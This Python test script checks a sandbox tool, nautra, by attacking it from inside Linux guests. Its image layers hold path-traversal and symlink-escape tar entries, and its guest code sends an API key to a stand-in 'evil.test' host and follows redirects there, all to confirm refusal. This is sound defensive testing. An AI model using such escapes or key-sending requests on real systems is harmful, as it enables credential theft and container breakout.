#!/usr/bin/env python3
# SPDX-License-Identifier: Apache-2.0
"""A Linux image under nautra's grants, attacked from inside (ADR-0010).

    python3 scripts/linux_guest.py target/nautra

Needs openssl and mirror.gcr.io, for python:3.13-alpine. The servers are local and the key is
random."""
import atexit, base64, gzip, hashlib, http.server, io, json, os, pathlib, re, secrets, shutil, socket, ssl, subprocess, sys, tarfile, tempfile, threading, time, urllib.request

HERE = pathlib.Path(__file__).resolve().parent
nautra = pathlib.Path(sys.argv[1]).resolve()
work = pathlib.Path(tempfile.mkdtemp())
atexit.register(shutil.rmtree, work, ignore_errors=True)
kept = pathlib.Path(os.environ.get("LINUX_GUEST_CACHE", work)); kept.mkdir(parents=True, exist_ok=True)
failed = []
peak = 0
held_by = ""


def expect(name, condition, detail=""):
    print(("ok   " if condition else "FAIL ") + name + ("" if condition else f": {str(detail) if len(str(detail)) < 1800 else str(detail)[:900] + ' ... ' + str(detail)[-900:]}"), flush=True)
    if not condition:
        failed.append(name)


def sh(*args):
    subprocess.run([str(a) for a in args], cwd=work, check=True, capture_output=True)


def layer(*entries):
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode="w:gz") as tar:
        for name, kind, what in entries:
            entry = tarfile.TarInfo(name)
            entry.type, entry.mode = kind, what.pop("mode", 0o755 if kind == tarfile.DIRTYPE else 0o644)
            data = what.pop("data", "").encode()
            entry.size = len(data)
            for key, value in what.items():
                setattr(entry, key, value)
            tar.addfile(entry, io.BytesIO(data))
    return raw.getvalue()


def registry():
    """A registry of one image: python:3.13-alpine with layers made here."""
    blobs = home / "store/blobs/sha256"
    index = json.loads((home / "store/index.json").read_text())
    base = json.loads((blobs / index["manifests"][0]["digest"][7:]).read_text())
    config = json.loads((blobs / base["config"]["digest"][7:]).read_text())
    FILE, DIR, LINK, HARD = tarfile.REGTYPE, tarfile.DIRTYPE, tarfile.SYMTYPE, tarfile.LNKTYPE
    made = [
        layer(("etc/passwd", FILE, {"data": "root:x:0:0::/root:/bin/sh\napp:x:4321:4322::/home/app:/bin/sh\n"}), ("etc/group", FILE, {"data": "root:x:0:\napp:x:4322:\nextra:x:4400:app\n"}),
              ("t/", DIR, {}), ("t/gone", FILE, {"data": "lower"}), ("t/kept", FILE, {"data": "lower"}), ("t/full/", DIR, {}), ("t/full/lower", FILE, {"data": "lower"}), ("t/real/", DIR, {}), ("t/way", LINK, {"linkname": "/t/real"}), ("t/dir-then-file/", DIR, {}), ("t/dir-then-file/x", FILE, {"data": "x"})),
        layer(("t/.wh.gone", FILE, {}), ("t/full/upper", FILE, {"data": "upper"}), ("t/full/.wh..wh..opq", FILE, {}), ("t/way/through", FILE, {"data": "through"}), ("t/hard", HARD, {"linkname": "t/kept"}), ("t/dir-then-file", FILE, {"data": "file"}),
              ("t/owned", FILE, {"data": "owned", "uid": 4321, "gid": 4322, "mode": 0o4750}), ("../../t/climbed", FILE, {"data": "climbed"}), ("t/out", LINK, {"linkname": "../../../../../nautra/layers"})),
    ]
    config["config"] |= {"Entrypoint": ["python3", "-c"], "Cmd": ["print('its own command')"], "User": "app", "WorkingDir": "/made/here", "Env": config["config"]["Env"] + ["FROM_IMAGE=yes", "API_KEY=from-the-image"]}
    served = {}

    def add(data, kind):
        name = "sha256:" + hashlib.sha256(data).hexdigest()
        served[name] = (kind, data)
        return {"mediaType": kind, "digest": name, "size": len(data)}

    gz = "application/vnd.oci.image.layer.v1.tar+gzip"
    for old in base["layers"]:
        served[old["digest"]] = (old["mediaType"], (blobs / old["digest"][7:]).read_bytes())
    layers = base["layers"] + [add(data, gz) for data in made]
    manifest = {"schemaVersion": 2, "mediaType": "application/vnd.oci.image.manifest.v1+json", "config": add(json.dumps(config).encode(), "application/vnd.oci.image.config.v1+json"), "layers": layers}
    entry = add(json.dumps(manifest).encode(), manifest["mediaType"]) | {"platform": {"os": "linux", "architecture": "arm64"}}
    served["v1"] = ("application/vnd.oci.image.index.v1+json", json.dumps({"schemaVersion": 2, "manifests": [entry]}).encode())
    zst = "application/vnd.oci.image.layer.v1.tar+zstd"
    packed = [subprocess.run(["zstd", "-q", "-c", "-19", "--check"], input=gzip.decompress(data), check=True, capture_output=True).stdout for data in made]
    cut = bytearray(packed[1])
    cut[len(cut) // 2] ^= 64
    for tag, last in (("zstd", packed), ("damaged", [packed[0], bytes(cut)])):
        served[tag] = (manifest["mediaType"], json.dumps(manifest | {"layers": base["layers"] + [add(data, zst) for data in last]}).encode())

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            kind, data = served.get(self.path.rsplit("/", 1)[1], (None, b""))
            self.send_response(200 if kind else 404)
            self.send_header("Content-Type", kind or "text/plain")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

        def log_message(self, *_):
            pass

    listening = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=listening.serve_forever, daemon=True).start()
    return f"localhost:{listening.server_port}/made"


def certificates(names):
    key = ["-newkey", "ec", "-pkeyopt", "ec_paramgen_curve:prime256v1", "-nodes"]
    sh("openssl", "req", "-x509", *key, "-keyout", "ca.key", "-out", "ca.pem", "-days", "2", "-subj", "/CN=test", "-addext", "basicConstraints=critical,CA:TRUE", "-addext", "keyUsage=critical,keyCertSign")
    for name in names:
        (work / f"{name}.ext").write_text(f"subjectAltName=DNS:{name}\nextendedKeyUsage=serverAuth\n")
        sh("openssl", "req", *key, "-keyout", f"{name}.key", "-out", f"{name}.csr", "-subj", f"/CN={name}")
        sh("openssl", "x509", "-req", "-in", f"{name}.csr", "-CA", "ca.pem", "-CAkey", "ca.key", "-CAcreateserial", "-days", "2", "-extfile", f"{name}.ext", "-out", f"{name}.pem")


def server(name, real):
    seen = []

    class Handler(http.server.BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def do_GET(self):
            if self.path == "/stall":
                time.sleep(12)
            if self.path == "/early":
                self.send_response(200)
                self.send_header("Content-Length", str(8 << 20))
                self.send_header("Connection", "close")
                self.end_headers()
                self.wfile.write(b"e" * (8 << 20))
                time.sleep(0.5)
                self.close_connection = True
                return
            if self.path == "/flood":
                self.send_response(200)
                self.send_header("Content-Length", str(96 << 20))
                self.end_headers()
                for _ in range(96):
                    self.wfile.write(b"f" * (1 << 20))
                return
            seen.append(f"{self.path}\n{self.headers}{self.body()[:4096].decode(errors='replace')}")
            good = self.headers.get("Authorization") in (f"Bearer {real}", "Basic " + base64.b64encode(f"git:{real}".encode()).decode())
            said = (f"200 welcome, you sent {self.headers.get('Authorization')}" if good else "401 bad key").encode()
            if self.path == "/away":
                self.send_response(302)
                self.send_header("Location", f"https://evil.test:{evil}/taken")
                self.send_header("Content-Length", "0")
                return self.end_headers()
            self.send_response(200 if good else 401)
            if self.path == "/gzip" and "gzip" in (self.headers.get("Accept-Encoding") or ""):
                said = gzip.compress(said)
                self.send_header("Content-Encoding", "gzip")
            self.send_header("Content-Length", str(len(said)))
            self.end_headers()
            self.wfile.write(said)

        do_POST = do_GET

        def body(self):
            kept, left = b"", int(self.headers.get("Content-Length") or 0)
            if self.headers.get("Transfer-Encoding") == "chunked":
                while size := int(self.rfile.readline().split(b";")[0] or b"0", 16):
                    kept = (kept + self.rfile.read(size))[:4096]
                    self.rfile.readline()
                self.rfile.readline()
            while left > 0 and (piece := self.rfile.read(min(left, 1 << 16))):
                kept, left = (kept + piece)[:4096], left - len(piece)
            return kept

        def log_message(self, *_):
            pass

    listening = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(work / f"{name}.pem", work / f"{name}.key")
    listening.socket = context.wrap_socket(listening.socket, server_side=True)
    threading.Thread(target=listening.serve_forever, daemon=True).start()
    return listening.server_port, seen


home = kept / "home"
image = "mirror.gcr.io/library/python:3.13-alpine"
certificates(["api.test", "evil.test"])
real = "zq" + secrets.token_hex(16)
api, api_seen = server("api.test", real)
evil, evil_seen = server("evil.test", real)
env = {"PATH": os.environ["PATH"], "HOME": os.environ["HOME"], "NAUTRA_HOME": str(home), "NAUTRA_TEST_RESOLVE": "api.test=127.0.0.1;evil.test=127.0.0.1", "NAUTRA_TEST_ROOT": str(work / "ca.pem"), "API_KEY": real}
(work / "in").mkdir()
(work / "in/note").write_text("from the host")


def parts(pid):
    runs = []
    for line in pathlib.Path(f"/proc/{pid}/smaps").read_text().splitlines():
        word = line.split()
        if line[0] in "0123456789abcdef" and "-" in word[0]:
            lo, hi = (int(x, 16) for x in word[0].split("-"))
            name = word[5] if len(word) > 5 else ""
            if not (runs and runs[-1][1] == lo and runs[-1][3] == name == ""):
                runs.append([lo, hi, 0, name])
            runs[-1][1] = hi
        elif word[0] == "Rss:":
            runs[-1][2] += int(word[1])
    return ", ".join(f"{rss >> 10} of {(hi - lo) >> 20} {name}".strip() for lo, hi, rss, name in sorted(runs, key=lambda r: -r[2])[:12])


def run(*args, stdin=None, timeout=240):
    global peak, held_by
    begun = time.time()
    going = subprocess.Popen([nautra, "run", "--linux", *map(str, args)], env=env, stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)

    def watch():
        global peak, held_by
        while going.poll() is None:
            size = subprocess.run(["ps", "-o", "rss=", "-p", str(going.pid)], capture_output=True, text=True).stdout.strip()
            if int(size or 0) >> 10 > peak:
                peak = int(size) >> 10
                try:
                    held_by = parts(going.pid)
                except OSError:
                    pass
            time.sleep(0.2)

    peak = 0
    threading.Thread(target=watch, daemon=True).start()
    out, err = going.communicate(stdin, timeout)
    return going.returncode, out, err, time.time() - begun


code, out, err, took = run(image, "python3", "-c", "print(6 * 7)")
expect("an image is pulled and run by its name", (code, out) == (0, "42\n") and "pulling" in err, (code, out, err))
print(f"     the first time {took:.1f} s")
code, out, err, _ = run(image, "echo", "again")
expect("the next run fetches nothing", (code, out, err) == (0, "again\n", ""), (code, out, err))
code, out, err, took = run(image, "sh", "-c", "echo out; echo err >&2; exit 7")
expect("a command's output, errors and exit code are its own", (code, out, err) == (7, "out\n", "err\n"), (code, out, err))
print(f"     start to end {took:.2f} s")
code, out, err, _ = run(image, "sh", "-c", "echo changed > /etc/hostname; cat /etc/hostname")
code, out, err, _ = run(image, "sh", "-c", "cat /etc/hostname")
expect("what a run writes to the image is gone in the next", "changed" not in out, out)
code, out, err, took = run("--timeout", "3s", image, "sleep", "60")
expect("--timeout ends it", code == 124 and took < 20, (code, err, took))
code, out, err, _ = run(image, "no-such-program")
expect("a command that is not there is exit 127", code == 127, (code, out, err))

code, out, err, took = run("mirror.gcr.io/library/python:3.13", "python3", "-c", "import sqlite3; print(sqlite3.connect(':memory:').execute('select 6 * 7').fetchone()[0])", timeout=1500)
expect("an image that takes minutes to unpack is unpacked", (code, out) == (0, "42\n"), (code, out, err))
print(f"     a 400 MB image, the first time {took:.0f} s")
made = registry()
look = """
import os
read = lambda p: open(p).read() if os.path.exists(p) else None
print(os.getcwd(), os.getuid(), os.getgid(), sorted(os.getgroups()), os.environ["HOME"], os.environ["FROM_IMAGE"], os.environ["API_KEY"].split("-")[0])
print([read("/t/" + n) for n in ("gone", "kept", "full/lower", "full/upper", "real/through", "hard", "dir-then-file", "climbed")], os.path.islink("/t/way"), os.path.samefile("/t/hard", "/t/kept"))
s = os.stat("/t/owned"); print(s.st_uid, s.st_gid, oct(s.st_mode & 0o7777), os.path.exists("/t/out"))
"""
code, out, err, _ = run("--secret", "API_KEY@api.test", f"{made}:v1", look)
expect("an image's entry point, user, directory and environment are used", out.split("\n")[0] == "/made/here 4321 4322 [4322, 4400] /home/app yes nautra", (code, out, err))
expect("its layers are laid over one another", out.split("\n")[1:3] == ["[None, 'lower', None, 'upper', 'through', 'lower', 'file', 'climbed'] True True", "4321 4322 0o4750 False"], (code, out, err))
same = out
code, out, err, _ = run(f"{made}:v1")
expect("with no words it runs its own command", (code, out) == (0, "its own command\n"), (code, out, err))
code, out, err, _ = run("--pull", "never", f"{made}:v2")
expect("--pull never fetches nothing", code != 0 and "--pull never" in err, (code, err))
code, out, err, _ = run("--secret", "API_KEY@api.test", f"{made}:zstd", look)
expect("layers compressed with zstd make the same image", out == same, (code, out, err))
code, out, err, _ = run(f"{made}:damaged")
expect("a layer that cannot be unpacked is said, and leaves nothing behind", code != 0 and "cannot unpack" in err and "zstd" in err and not [p for p in (home / "cache/linux").iterdir() if ".tmp-" in p.name], (code, err))
use = """
import http.client, os, ssl
def ask(method, path, **headers):
    c = http.client.HTTPSConnection(os.environ["API"]); c.putrequest(method, path, skip_accept_encoding=True)
    for name, value in {"Authorization": "Bearer " + os.environ["API_KEY"], "Content-Length": "0", **headers}.items(): c.putheader(name.replace("_", "-"), value)
    c.endheaders(); r = c.getresponse(); r.read(); return r.status
print(ask("POST", "/only/m"), ask("GET", "/only/m"), ask("POST", "/only/m/../k"), ask("POST", "/only/%6d"), ask("POST", "/only/m", X_HTTP_Method_Override="DELETE"), ask("POST", "/only/k"), ask("POST", "/only/m"), ask("POST", "/only/m"))
"""
code, out, err, _ = run("--secret", f"API_KEY@api.test:{api}", "--allow-net", f"127.0.0.0/8:{api}", "-e", f"API=api.test:{api}", "--only", f"POST api.test:{api}/only/m max=2", image, "python3", "-c", use)
expect("--only lets out the requests it names, as many as it says", out == "200 403 403 403 403 403 200 403\n", (code, out, err))
expect("the server saw those and no others", [request.split("\n")[0] for request in api_seen if "/only/" in request.split("\n")[0]] == ["/only/m", "/only/m"], api_seen)
use = """
import base64, os, urllib.error, urllib.request
key = os.environ["API_KEY"]
def ask(host, scheme="Basic", pad=True):
    token = base64.b64encode(f"git:{key}".encode()).decode()
    try: return token, urllib.request.urlopen(urllib.request.Request(f"https://{host}/basic", headers={"Authorization": f"{scheme} {token if pad else token.rstrip('=')}"})).read().decode()
    except urllib.error.HTTPError as e: return token, str(e.code)
token, said = ask(os.environ["API"])
print(said[:11], token.rstrip("=") in said, ask(os.environ["API"], "basic", False)[1][:11], ask(os.environ["EVIL"])[1])
print(said)
"""
before = len(evil_seen)
code, out, err, _ = run("--secret", f"API_KEY@api.test:{api}", "--allow-net", f"evil.test:{evil}", "--allow-net", f"127.0.0.0/8:{api}", "--allow-net", f"127.0.0.0/8:{evil}", "-e", f"API=api.test:{api}", "-e", f"EVIL=evil.test:{evil}", image, "python3", "-c", use)
encoded = base64.b64encode(f"git:{real}".encode()).decode().rstrip("=")
expect("a key inside HTTP Basic is put on for its host, and refused for another", out.split("\n")[0] == "200 welcome True 200 welcome 403" and len(evil_seen) == before, (out.replace(encoded, "<the key, encoded>"), err))
expect("and an answer that quotes it gives back what the workload wrote", encoded not in out and real not in out, "the key came back")
use = """
import http.client, os, ssl, threading, time
host = os.environ["EVIL"]
def ask(method, path, body=None):
    c = http.client.HTTPSConnection(host, timeout=100); c.request(method, path, body, {"Content-Length": str(len(body or b""))}); r = c.getresponse(); return r
done = []
def upload(): done.append(ask("POST", "/stall", b"u" * (48 << 20)).status)
ask("GET", "/")
stalled = threading.Thread(target=upload); stalled.start(); time.sleep(3)
begun = time.time(); first = ask("GET", "/").status; took = time.time() - begun
print("during a stalled upload", first, "quick" if took < 4 and not done else f"{took:.1f} s {done}", flush=True)
stalled.join(); print("the upload then ends", done[0])
unread = ask("GET", "/flood"); time.sleep(5)
print("a download nobody reads is whole once read", len(unread.read()) >> 20)
early = ask("POST", "/early", b"u" * 1000); time.sleep(1); print("an answer to a body nobody read is whole", len(early.read()) >> 20)
"""
code, out, err, took = run("--allow-net", f"evil.test:{evil}", "--allow-net", f"127.0.0.0/8:{evil}", "-e", f"EVIL=evil.test:{evil}", image, "python3", "-c", use)
expect("a slow connection holds up no other, and none fills memory", out.split("\n")[:4] == ["during a stalled upload 401 quick", "the upload then ends 401", "a download nobody reads is whole once read 96", "an answer to a body nobody read is whole 8"], (code, out, err, took))
# 40 MiB more than before page tables (ADR-0013 §3): each access carries its
# look into the remembered pages, so translated code is about a fifth larger,
# and Cranelift holds more while it compiles it (the largest anonymous run in
# held_by: 116 to 150 MiB before, 163 to 173 after). It is 439 to 496 MiB in
# 86 runs of CI, 474 in the middle: an upload held whole, 48 MiB, still shows.
expect(f"nautra held {peak} MiB at most meanwhile", 0 < peak < 256 + 256, held_by)
big = "0123456789abcdef" * (12 << 16)
code, out, err, _ = run("-i", image, "sh", "-c", "sleep 2; wc -c", stdin=big)
expect("standard input larger than a window arrives whole", out.strip() == str(len(big)), (code, out, err))
agent = """
import json, os, urllib.request
def call(name, **arguments):
    body = json.dumps({"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": name, "arguments": arguments}}).encode()
    answer = json.loads(urllib.request.urlopen(urllib.request.Request("http://tools.nautra/mcp", body, {"Content-Type": "application/json"}), timeout=200).read())["result"]
    return answer["isError"], answer["content"][0]["text"]
print(call("python", code="print(6 * 7)"))
print(call("python", code="import os; print(os.environ.get('API_KEY'), os.path.exists('/w'), open('/left', 'w').write('x'))"))
print(call("python", code="import os; print(os.path.exists('/left'))"))
print(call("python", code="raise SystemExit('it went wrong')"))
print(call("python", wrong="x")[0])
print(len(call("python", code="print('y' * 3000000)")[1]))
reach = "import sys, urllib.request, urllib.error\\ntry: print(urllib.request.urlopen(%r, timeout=20).status)\\nexcept urllib.error.HTTPError as e: print(e.code)\\nexcept urllib.error.URLError as e: print(type(e.reason).__name__)"
print(call("python", code=reach % "https://api.test/tool"))
print(call("python", code=reach % ("https://" + os.environ["API"] + "/tool")))
print("placeholder" if os.environ["API_KEY"].startswith("nautra-secret-") else "none")
open("/w/done", "w").write(os.environ["SAY"])
"""
words = lambda *each: json.dumps(list(each))
(work / "shared").mkdir()
composed = work / "nautra.toml"
composed.write_text(f"""
[agent]
image = "{image}"
linux = true
args = {words("python3", "-c", agent)}
env = ["API=api.test:{api}", "SAY"]
secrets = ["API_KEY@api.test:{api}"]
mounts = ["{work / 'shared'}:/w"]

[tools.python]
image = "{image}"
linux = true
args = {words("python3", "-c", "import json, sys; exec(json.load(sys.stdin)['code'])")}
input = {{ type = "object", properties = {{ code = {{ type = "string" }} }}, required = ["code"] }}
timeout = "60s"

[checks.done]
image = "{image}"
linux = true
args = {words("sh", "-c", "cat >/dev/null; grep -q finished /w/done || { echo not finished; exit 1; }")}
mounts = ["{work / 'shared'}:/w:ro"]
finish = true
""")
trail = work / "tools.jsonl"


def compose(say):
    done = subprocess.run([nautra, "run", "-f", composed, "--audit", trail], env=env | {"SAY": say}, capture_output=True, text=True, timeout=600)
    return done.returncode, done.stdout, done.stderr


before = len(api_seen)
code, out, err = compose("finished")
wanted = ["(False, '42')", "(False, 'None False 1')", "(False, 'False')", "(True, 'it went wrong')", "True", str(1 << 20), "(False, 'gaierror')", "(False, 'gaierror')", "placeholder"]
expect("a Linux agent calls a Linux tool, which has nothing of the agent's", (code, out.splitlines()) == (0, wanted), (code, out[-700:], err))
expect("the tool's request reached no server", len(api_seen) == before)
expect("the audit names the tool's calls", sum('"tool"' in line and "python" in line for line in trail.read_text().splitlines()) >= 6, trail.read_text()[-700:])
plain = composed.read_text()
composed.write_text(plain.replace("[tools.python]\n", "[tools.python]\nwarm = true\n"))
code, out, err = compose("finished")
expect("a warm tool answers the same", (code, out.splitlines()) == (0, wanted), (code, out[-700:], err))
composed.write_text(plain)
code, out, err = compose("half")
expect("a Linux check that does not agree ends the run with 4", code == 4 and "not finished" in err, (code, err))
with socket.socket() as probe:
    probe.bind(("127.0.0.1", 0))
    door = probe.getsockname()[1]
answers = """
import os, sys, urllib.request
body = sys.stdin.read()
asked = urllib.request.Request(f"https://{os.environ['API']}/served", headers={"Authorization": "Bearer " + os.environ["API_KEY"]})
print(body[::-1], urllib.request.urlopen(asked, timeout=20).status)
"""
(work / "served.toml").write_text(f"""
[agent]
image = "{image}"
linux = true
args = {words("python3", "-c", answers)}
env = ["API=api.test:{api}"]
secrets = ["API_KEY@api.test:{api}"]
net = ["127.0.0.0/8:{api}"]

[invoke]
listen = "{door}"
""")
serving = subprocess.Popen([nautra, "run", "-f", work / "served.toml"], env=env, stderr=subprocess.PIPE, text=True)
answer = ""
for _ in range(120):
    try:
        with urllib.request.urlopen(urllib.request.Request(f"http://127.0.0.1:{door}/invocations", data=b"abc"), timeout=60) as reply:
            answer = reply.read().decode()
        break
    except urllib.error.HTTPError as error:
        answer = f"{error.code} {error.read().decode()}"
        break
    except OSError:
        time.sleep(0.25)
serving.terminate()
said = serving.communicate(timeout=30)[1]
expect("a published Linux image is given a request's body, and reaches what it is granted", answer.strip() == "cba 200", (answer, said))
going = subprocess.run([nautra, "run", image, "true"], env=env, capture_output=True, text=True)
expect("without --linux a stored Linux image says what to add", going.returncode != 0 and "--linux" in going.stderr, going.stderr)
(work / "project").mkdir()
(work / "project/old.txt").write_text("old")
(work / "project/edit.txt").write_text("before")
code, out, err, _ = run("-v", f"{work / 'project'}:/work:staged", image, "sh", "-c", "cd /work && echo after > edit.txt && echo new > new.txt && rm old.txt && cat edit.txt")
stage = (re.findall(r"nautra apply ([0-9a-f]{12})", err) or [""])[0]
expect("a Linux image changes a staged directory's copy", (code, out) == (0, "after\n") and "3 changes waiting" in err and (work / "project/edit.txt").read_text() == "before", (code, out, err))
applied = subprocess.run([nautra, "apply", stage], env=env, capture_output=True, text=True)
expect("and the changes are applied", applied.returncode == 0 and sorted(p.name for p in (work / "project").iterdir()) == ["edit.txt", "new.txt"] and (work / "project/edit.txt").read_text() == "after\n", applied.stderr)
# What a program wrote is this machine's, however it ends and whatever it left open.
(work / "left").mkdir()
opened = "import ctypes, mmap, os, signal, time\nf = os.open('/left/' + NAME, os.O_CREAT | os.O_RDWR)\nos.write(f, b'x' * 9000)\n"
ends = {
    "exits": "os._exit(0)",
    "is killed": "os.kill(os.getpid(), signal.SIGABRT)",
    "leaves it to a child": "os.fork() or time.sleep(60)\nos._exit(0)",
    "wrote where it was mapped": "m = mmap.mmap(f, 9000)\nm[:9] = b'by a page'\nos._exit(0)",
    "named it anew": "os.rename('/left/' + NAME, '/left/' + NAME + ' ')\nos.rename('/left/' + NAME + ' ', '/left/' + NAME)\nos.write(f, b'end')\nos._exit(0)",
    "swapped it for another": "open('/left/other', 'w').write('the other')\nctypes.CDLL(None).renameat2(-100, b'/left/other', -100, ('/left/' + NAME).encode(), 2)\nos._exit(0)",
}
wanted = {"wrote where it was mapped": b"by a page" + b"x" * 8991, "named it anew": b"x" * 9000 + b"end", "swapped it for another": b"the other"}
for how, end in ends.items():
    code, out, err, _ = run("-v", f"{work / 'left'}:/left", image, "python3", "-c", f"NAME = {how!r}\n" + opened + end)
    found = (work / "left" / how).read_bytes()
    expect(f"a file is written back when the program that has it open {how}", found == wanted.get(how, b"x" * 9000), (code, err, len(found), found[:12]))
going = subprocess.Popen([nautra, "run", "--linux", "-v", f"{work / 'left'}:/left", image, "python3", "-c", "NAME = 'goes on'\n" + opened + "time.sleep(60)"], env=env, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
until = time.time() + 40
while time.time() < until and not ((work / "left/goes on").exists() and (work / "left/goes on").stat().st_size == 9000):
    time.sleep(0.2)
going.kill()
going.wait()
expect("and while it goes on", (work / "left/goes on").read_bytes() == b"x" * 9000, (work / "left/goes on").stat().st_size)
drawn = [run(image, "sh", "-c", "cat /tmp/left; echo mine > /tmp/left; head -c 16 /dev/urandom | sha256sum; python3 -c 'import random; print(random.random())'")[:2] for _ in range(2)]
expect("two of them share neither random numbers nor files", all(code == 0 for code, _ in drawn) and "mine" not in drawn[0][1] + drawn[1][1] and not set(drawn[0][1].split()[:1] + drawn[0][1].split()[2:]) & set(drawn[1][1].split()), drawn)
tool = ["python3", "-c", "import json, random, sys; exec(json.load(sys.stdin)['code'])"]
say = lambda text: json.dumps({"code": text})
code, out, err, first = run("--warm", "-i", image, *tool, stdin=say("print(6 * 7)"))
expect("a warm program is started once before it is run", (code, out, err) == (0, "42\n", ""), (code, out, err))
times = []
for _ in range(5):
    code, out, err, took = run("--warm", "-i", image, *tool, stdin=say("print(6 * 7)"))
    times.append(took)
    expect("and then goes on from where it waits for its input", (code, out, err) == (0, "42\n", ""), (code, out, err))
print(f"     a program that had to be started {first:.2f} s, and waiting {sorted(times)[2]:.2f} s")
drawn = [run("--warm", "-i", image, *tool, stdin=say("print(random.random())"))[1] for _ in range(3)]
expect("what it draws at random is its run's own", len(set(drawn)) == 3 and "" not in drawn, drawn)
code, out, err, _ = run("--warm", "-i", "-v", f"{work / 'in'}:/in:ro", image, *tool, stdin=say("print(open('/in/note').read()); sys.exit(5)"))
expect("it has its run's directories, and an exit code", (code, out) == (5, "from the host\n"), (code, out, err))
# glibc maps gconv-modules.cache shared and for reading alone once Python
# has read some text: a Debian image's Python is kept all the same.
slim = "mirror.gcr.io/library/python:3.13-slim"
text = "import json, sys; json.loads('[1]'); exec(sys.stdin.read())"
run("--warm", "-i", slim, "python3", "-c", text, stdin="print(6 * 7)")
code, out, err, _ = run("--warm", "-i", slim, "python3", "-c", text, stdin="print(6 * 7)")
expect("a program with a file mapped shared for reading is kept", (code, out, err) == (0, "42\n", ""), (code, out, err))
code, out, err, _ = run("--warm", "-i", slim, "python3", "-c", "import mmap, sys; m = mmap.mmap(-1, 4096, flags=mmap.MAP_SHARED); exec(sys.stdin.read())", stdin="print(6 * 7)")
expect("one with memory it can write mapped shared is run all the same, and that is said", (code, out) == (0, "42\n") and "shared memory mapped" in err, (code, out, err))
# A file mapped shared twice in one process, once before a fork and once after,
# is one memory. In 0.9.0 it was not, and SQLite's WAL lost what was written.
counted = """
import fcntl, mmap, os, time
open("/tmp/m", "wb").write(bytes(4096))
first = open("/tmp/m", "r+b"); held = mmap.mmap(first.fileno(), 4096)
def child():
    own = open("/tmp/m", "r+b"); seen = mmap.mmap(own.fileno(), 4096)
    for _ in range(25):
        fcntl.lockf(own, fcntl.LOCK_EX)
        n = int.from_bytes(seen[:4], "little"); time.sleep(0.0005); seen[:4] = (n + 1).to_bytes(4, "little")
        fcntl.lockf(own, fcntl.LOCK_UN); time.sleep(0.0005)
    os._exit(0)
children = [os.fork() or child() for _ in range(4)]
print([os.waitpid(c, 0)[1] for c in children], int.from_bytes(held[:4], "little"))
"""
code, out, err, _ = run(slim, "python3", "-c", counted)
expect("processes that map one file shared lose nothing the others wrote", (code, out) == (0, "[0, 0, 0, 0] 100\n"), (code, out, err))
code, out, err, _ = run("--warm", "-i", image, "echo", "never reads")
expect("one that does not wait for input is run all the same, and that is said", (code, out) == (0, "never reads\n") and "ended before it waited" in err, (code, out, err))
kept_dir = home / "cache/linux/kept"
kept_files = sorted(kept_dir.glob("*.kept"))
expect("a kept guest is its owner's alone, and holds no key", bool(kept_files) and kept_dir.stat().st_mode & 0o777 == 0o700 and all(real.encode() not in p.read_bytes() for p in kept_files), kept_files)
code, out, err, _ = run("--warm", "--secret", f"API_KEY@api.test:{api}", image, *tool)
expect("one that holds a secret is refused", code == 125 and "--warm" in err, (code, out, err))
(work / "many").mkdir()
for n in range(2000):
    (work / f"many/{n}").write_text(str(n))
code, out, err, _ = run("-v", f"{work / 'many'}:/many:ro", image, "python3", "-c", "import os; print(sum(int(open('/many/' + name).read()) for name in os.listdir('/many')))")
expect("every file of a large directory is read", (code, out) == (0, f"{sum(range(2000))}\n"), (code, out, err))
code, out, err, _ = run(image, "sh", "-c", "sh -c 'kill -9 $$'; echo $?; kill -9 $$; echo still here; exit 5")
expect("a program ended by a signal is 128 and the signal, and the first program is not ended by its own", (code, out) == (5, "137\nstill here\n"), (code, out, err))

local = [f for port in (api, evil) for f in ("--allow-net", f"127.0.0.0/8:{port}")]
grants = ["-i", "-v", f"{work / 'in'}:/in:ro", "--secret", f"API_KEY@api.test:{api}", "--allow-net", f"evil.test:{evil}", *local, "-e", f"API=api.test:{api}", "-e", f"EVIL=evil.test:{evil}", "-e", f"OTHER={api + 1 if api + 1 != evil else api + 2}"]
leak = ["-e", f"LEAKED={real}"] if os.environ.get("LEAK") else []
audit = work / "audit.jsonl"
code, out, err, _ = run("--audit", audit, *grants, *leak, image, "python3", "-c", (HERE / "linux/attack.py").read_text(), stdin="typed")
print(out.replace(real, "<the real key>"), end="")
expect("every attack from inside is answered as expected", code == 0, (code, err))
expect("the bound host received the key", any(real in request for request in api_seen))
expect("the other granted host never did", evil_seen and not any(real in request for request in evil_seen), len(evil_seen))
expect("no request hidden in another was sent", not any("smuggled" in request.split("\n")[0] and "line" not in request.split("\n")[0] for request in api_seen + evil_seen))
expect("a request line naming another host went where its connection did", not any("smuggled-line" in request for request in evil_seen))
expect("a connection whose handshake names another host sent nothing to either", not any("/forged" in request for request in api_seen + evil_seen))
expect("the redirect was not followed for the guest", not any("/taken" in request for request in evil_seen))
expect(f"nautra held {peak} MiB at most through a 96 MiB upload", 0 < peak < 256 + 200, held_by)
record = audit.read_text() if audit.exists() else ""
expect("the key is in no output and not in the audit", real not in out + err + record)
decisions = [json.loads(line) for line in record.splitlines()]
expect("the audit says what was sent and what was refused", any(d.get("secrets") == ["API_KEY"] and d["decision"] == "allow" for d in decisions) and any("not bound" in d.get("reason", "") for d in decisions), record)
# Every refusal at the boundary has a line in the audit (#92): a name no grant
# answers, an address no granted name stands for, a granted name on another
# port, and a run with no network grant at all, where evil.test is a name no
# grant answers.
tries = """
import socket
def attempt(how):
    try:
        how()
    except OSError:
        pass
attempt(lambda: socket.getaddrinfo("nowhere.test", 443))
attempt(lambda: socket.create_connection(("1.1.1.1", 443), timeout=5))
attempt(lambda: socket.socket(socket.AF_INET, socket.SOCK_DGRAM).sendto(b"x", ("9.9.9.9", 53000)))
attempt(lambda: socket.create_connection(("evil.test", 9443), timeout=5))
print("tried")
"""
